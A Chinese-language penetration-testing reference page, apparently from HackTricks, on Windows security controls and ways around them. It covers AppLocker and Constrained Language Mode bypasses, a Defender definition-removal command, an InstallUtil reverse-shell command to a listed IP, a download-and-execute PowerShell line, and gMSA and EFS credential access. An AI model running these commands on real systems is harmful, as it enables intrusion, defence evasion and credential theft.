# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows 安全控制

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker 策略

应用程序白名单是经批准、允许在系统上存在并运行的软件应用程序或可执行文件列表。其目的是保护环境免受有害恶意软件以及不符合组织特定业务需求的未批准软件的侵害。

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) 是 Microsoft 的**应用程序白名单解决方案**，为系统 管理员提供对**用户可以运行哪些应用程序和文件**的控制。它可以对可执行文件、脚本、Windows 安装程序文件、DLL、打包应用以及打包应用安装程序进行**精细控制**。\
组织通常会**阻止 cmd.exe 和 PowerShell.exe**，并限制对某些目录的写入权限，**但这些措施都可以被绕过**。

### <span class="translation-source-anchor" id="check"></span>检查

检查哪些文件/扩展名被列入黑名单/白名单：

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` 会根据 AppLocker 策略，评估特定身份是否可运行候选文件。请测试将用于执行有效负载的帐户，因为规则可以针对用户或组；`Get-AppLockerFileInformation` 也很有用，可用于检查规则可能匹配的路径、哈希值和发布者元数据。<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

在将测试结果中的拒绝视为强制阻止之前，请检查该规则集合的**有效强制执行模式**以及 Application Identity 服务。`AuditOnly` 会评估规则，但仍允许执行， 而当该集合包含规则时，`NotConfigured` 并不等同于禁用。<sup>[[7]](#references)</sup>如果 `AppIDSvc` 已停止，AppLocker 将无法强制执行策略。<sup>[[9]](#references)</sup>这些检查有助于区分 实际绕过与策略从未阻止该文件这两种情况。

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

如需进行受控执行测试，请对照 AppLocker 事件日志：**8003/8006** 表示在审核模式下 EXE/DLL 或脚本/MSI 本应被阻止；**8004/8007** 表示文件确实被阻止。请使用与预期执行路径相同的文件类型和身份进行测试。<sup>[[8]](#references)</sup>

此注册表路径包含 AppLocker 应用的配置和策略，可用于检查系统当前强制执行的规则：

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>绕过

- 可用于绕过 AppLocker 策略的**可写文件夹**：如果 AppLocker 允许在 `C:\Windows\System32` 或 `C:\Windows` 中执行任何内容，就存在可供利用的**可写文件夹**来**绕过策略**。

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- 常见的**受信任** [**“LOLBAS”**](https://lolbas-project.github.io/)二进制文件也可用于绕过 AppLocker。
- **编写不当的规则也可能被绕过**
  - 例如，**`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**，你可以在任意位置创建一个名为 **`allowed` 的文件夹**，这样就能获得允许。
  - 组织通常也会着重于**阻止 `%System32%\WindowsPowerShell\v1.0\powershell.exe` 可执行文件**， 却忽略了**其他** [**PowerShell 可执行文件的位置**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations)，例如 `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` 或 `PowerShell_ISE.exe`。
- **很少启用 DLL 强制执行**，因为这会增加系统负载，而且需要进行大量测试以确保不会造成故障。因此，利用 **DLL 作为后门有助于绕过 AppLocker**。
- 你可以使用 [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) 或 [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) 在任何进程中**执行 Powershell** 代码并绕过 AppLocker。更多信息请查看：[https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>凭据存储

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>安全帐户管理器（SAM）

本地凭据存储在此文件中，密码经过哈希处理。

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>本地安全机构（LSA）- LSASS

出于单点登录的需要，此子系统会将**凭据**（哈希值）**保存在** **内存**中。\
**LSA** 管理本地的**安全策略**（密码策略、用户权限等）、**身份验证**、**访问令牌**等。\
对于本地登录，LSA 会在 **SAM** 文件中**检查**提供的凭据；对于域用户，则会与**域控制器** **通信**以完成身份验证。

**凭据**会**保存在** **LSASS 进程**中：Kerberos 票证、NT 和 LM 哈希，以及可轻易解密的密码。

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA 机密

LSA 可以将一些凭据保存在磁盘上：

- Active Directory 计算机帐户的密码（域控制器无法访问时）。
- Windows 服务帐户的密码
- 计划任务的密码
- 其他（IIS 应用程序的密码等）

### NTDS.dit

它是 Active Directory 的数据库，仅存在于域控制器中。

## <span class="translation-source-anchor" id="defender"></span>防御者

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) 是一款防病毒软件，适用于 Windows 10、Windows 11 以及多个版本的 Windows Server。它会**阻止** **`WinPEAS`** 等常见的渗透测试工具。不过，有办法可以**绕过这些保护措施**。

### <span class="translation-source-anchor" id="check-1"></span>检查

若要查看 **Defender** 的**状态**，可以运行 PS cmdlet **`Get-MpComputerStatus`**（检查 **`RealTimeProtectionEnabled`** 的值以确认它是否处于活动状态）：

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

若要枚举相关信息，也可以运行：

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>加密文件系统 (EFS)

EFS 通过加密保护文件，使用一种称为**对称密钥**的密钥，即**文件加密密钥 (FEK)**。此密钥使用用户的**公钥**加密，并存储在文件的 NTFS `$EFS` 元数据（`$LOGGED_UTILITY_STREAM`）中，**而不是**普通的 `$DATA`备用数据流中。<sup>[[10]](#references)</sup>需要解密时， 用户数字证书中对应的**私钥**会解包 FEK。已配置的数据恢复代理 (DRA) 在数据恢复字段中保存了一份单独加密的 FEK 副本。<sup>[[13]](#references)</sup>

**无需用户主动操作的解密情形**包括：

- 将文件或文件夹移动到非 EFS 文件系统（例如 [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table)）时，它们会自动解密。
- 通过 SMB/CIFS 协议在网络上传输的加密文件，会在传输前解密。

这种加密方式使所有者能够**透明地访问**加密文件。但是，仅更改所有者的密码并登录，并不能解密文件。

**要点**：

- EFS 使用对称 FEK，并以用户的公钥加密该密钥。
- 解密时使用用户的私钥来访问 FEK。
- 在特定情况下会自动解密，例如复制到 FAT32 或通过网络传输。
- 所有者无需执行额外操作即可访问加密文件。

### <span class="translation-source-anchor" id="check-efs-info"></span>检查 EFS 信息

不要根据 `%APPDATA%\Microsoft\Protect` 推断是否使用了 EFS：它存储着许多 Windows 功能使用的 DPAPI 主密钥。<sup>[[19]](#references)</sup>相反，应使用 `cipher /c "C:\path\file"` 检查加密文件，以列出其用户证书和恢复证书。`cipher /e` 和 `cipher /d` 可为拥有匹配私钥的主体加密和解密文件。<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>解密 EFS 文件

如果 `cipher /c` 列出了恢复证书，并且你在 PFX 文件中拥有其**匹配的 DRA 私钥**，请将该 PFX 导入当前用户的证书存储区， 然后解密文件。<sup>[[11]](#references)[[12]](#references)</sup>新生成的 DRA 证书无法解密旧文件：加密文件时必须已包含该证书的公钥。仅有 NTFS ACL 访问权限或重置账户密码，都无法提供所需的私钥。<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>成为 Authority System

此方法要求**受害用户**在主机上**运行**一个**进程**。如果满足此条件，可在 `meterpreter` 会话中模拟该用户的进程令牌（使用 `incognito` 中的 `impersonate_token`）。或者，你可以 `migrate` 到用户的进程中。

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>获取用户密码

Mimikatz 可以导入用户的证书和私钥，然后用它们解密受 EFS 保护的文件。<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>组托管服务帐户（gMSA）

Microsoft 开发了 **组托管服务帐户（gMSA）**，以简化 IT 基础设施中服务帐户的管理。与通常启用“**密码永不过期**”设置的传统服务帐户不同，gMSA 提供了更安全且更易于管理的解决方案：

- **自动密码管理**：gMSA 使用复杂的 240 字节密码，通常每 30 天轮换一次。域控制器使用 KDS 密钥材料推导密码，从而无需手动更新密码。<sup>[[16]](#references)[[20]](#references)</sup>
- **增强安全性**：这些帐户不会被锁定，也不能用于交互式登录，从而提升了安全性。
- **支持多个主机**：gMSA 可在多个主机之间共享，因此非常适合在多台服务器上运行的服务。
- **支持计划任务**：与托管服务帐户不同，gMSA 支持运行计划任务。
- **简化 SPN 管理**：当计算机的 sAMaccount 信息或 DNS 名称发生更改时，系统会自动更新服务主体名称（SPN），从而简化 SPN 管理。

域控制器在读取时，会根据 KDS 推导出的密码材料构造 LDAP 属性 _**msDS-ManagedPassword**_；该值并不是独立存储的密码。它通常每 30 天更改一次。<sup>[[20]](#references)</sup> 返回的 [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) **不是加密后的密码**：其 `CurrentPassword` 字段包含明文密码。<sup>[[14]](#references)</sup> 访问权限会依据 `msDS-GroupMSAMembership` 进行检查，因此任何被授予读取权限的主体都属于审查范围， 不只是管理员或服务主机。<sup>[[15]](#references)</sup> LDAP 连接必须提供机密性保护，例如使用 LDAPS 或 SASL 封装。<sup>[[20]](#references)</sup>

有关 KDS 根密钥泄露后离线推导密码的信息，请参阅 [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md)。

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

你可以使用 [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**：** 读取此密码

```
/GMSAPasswordReader --AccountName jkohler
```

[**在这篇文章中了解更多信息**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

此外，请查看此[网页](https://cube0x0.github.io/Relaying-for-gMSA/)，了解如何执行 **NTLM 中继攻击**以**读取** **gMSA** 的**密码**。<sup>[[3]](#references)</sup>

## LAPS

枚举时，请区分**旧版 Microsoft LAPS**与原生的 **Windows LAPS** 实现。Windows LAPS 随 2023 年 4 月 11 日的 Windows 更新发布，可将受管理的本地管理员密码备份到 **Windows Server Active Directory** 或 **Microsoft Entra ID**。在由 AD 支持的部署中，它还可以加密密码、保留加密密码历史记录，并管理域控制器的 DSRM 密码。可下载的旧版 MSI 在较新的 Windows 版本中已弃用，但 Windows LAPS 可以在旧版仿真模式下运行。<sup>[[6]](#references)</sup>

由于旧版 Microsoft LAPS 和 Windows LAPS 是不同的实现，在应用针对特定属性或 cmdlet 的攻击之前，应先确认部署的是哪一种。链接页面介绍了发现、ACL 枚举、检索、过期时间操纵和离线恢复，此处不再重复这些步骤。<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PowerShell 受限语言模式

PowerShell [**受限语言模式**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **会禁用许多有效使用 PowerShell 所需的功能**，例如阻止使用 COM 对象、仅允许使用经过批准的 .NET 类型，以及限制基于 XAML 的工作流、PowerShell 类等。

### <span class="translation-source-anchor" id="check-2"></span>**检查**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>绕过

`powershell.exe -Version 2` 仅在安装了可选 PowerShell 2 引擎的主机上，才是一种旧版降级方法。更新后的 Windows 11 24H2 或 Windows Server 2025 已不再包含该引擎；不要将其视为当前可用的 CLM 绕过方法。<sup>[[17]](#references)</sup>在应用程序控制策略下，PowerShell 会以受限语言模式运行不受信任的代码， 而受策略信任的脚本则可以在完整语言模式下运行。<sup>[[18]](#references)</sup>

对于较旧的配置，可以使用 [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM)。\
**要编译它，你可能需要** **** _**添加引用**_ -> _浏览_ ->_浏览_ -> 添加 `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll`，并**将项目更改为 .Net4.5**。

#### <span class="translation-source-anchor" id="direct-bypass"></span>直接绕过：

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>反向 Shell：

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

你可以使用 [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) 或 [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) 在任意进程中**执行 PowerShell** 代码，从而绕过受限模式。更多信息请查看：[https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PowerShell 执行策略

默认情况下，该策略设置为**受限。** 绕过此策略的主要方法：<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

更多内容请见[此处](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>安全支持提供程序接口（SSPI）

这是用于对用户进行身份验证的 API。

SSPI 负责为需要通信的两台计算机找到合适的协议。首选方法是 Kerberos。随后，SSPI 会协商所使用的身份验证协议；这些协议称为安全支持提供程序（SSP）， 它们以 DLL 的形式存在于每台 Windows 计算机中，而且两台计算机必须支持相同的协议才能进行通信。

### <span class="translation-source-anchor" id="main-ssps"></span>主要安全支持提供程序（SSP）

- **Kerberos**：首选项
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** 和 **NTLMv2**：出于兼容性考虑
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**：用于 Web 服务器和 LDAP，密码以 MD5 哈希形式保存
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**：SSL 和 TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**：用于协商要使用的协议（Kerberos 或 NTLM，默认使用 Kerberos）
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>协商可以提供多种方法，也可以只提供一种。

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - 用户帐户控制

[用户帐户控制 (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) 是一项功能，可在执行**需要提升权限的活动时显示同意提示**。

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [绕过 AppLocker 和 PowerShell 受限语言模式](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [操作指南 ~ 解密 EFS 文件](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [针对 gMSA 的中继攻击](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [绕过 PowerShell 执行策略的 15 种方法](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [使用 AppLocker Windows PowerShell cmdlet](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Windows LAPS 概述](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [使用 AppLocker 规则](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [使用事件查看器配合 AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [AppLocker 进程和交互](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [文件流（本地文件系统）](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Cipher 命令](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Certutil 命令](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [备份恢复代理 EFS 私钥](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [ms-DS-GroupMSAMembership 属性](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [安全组托管服务帐户](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [从 Windows 客户端中删除的功能](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [使用应用程序控制保护 PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [事件 4693 和 DPAPI 主密钥](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [msDS-ManagedPassword 构造](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
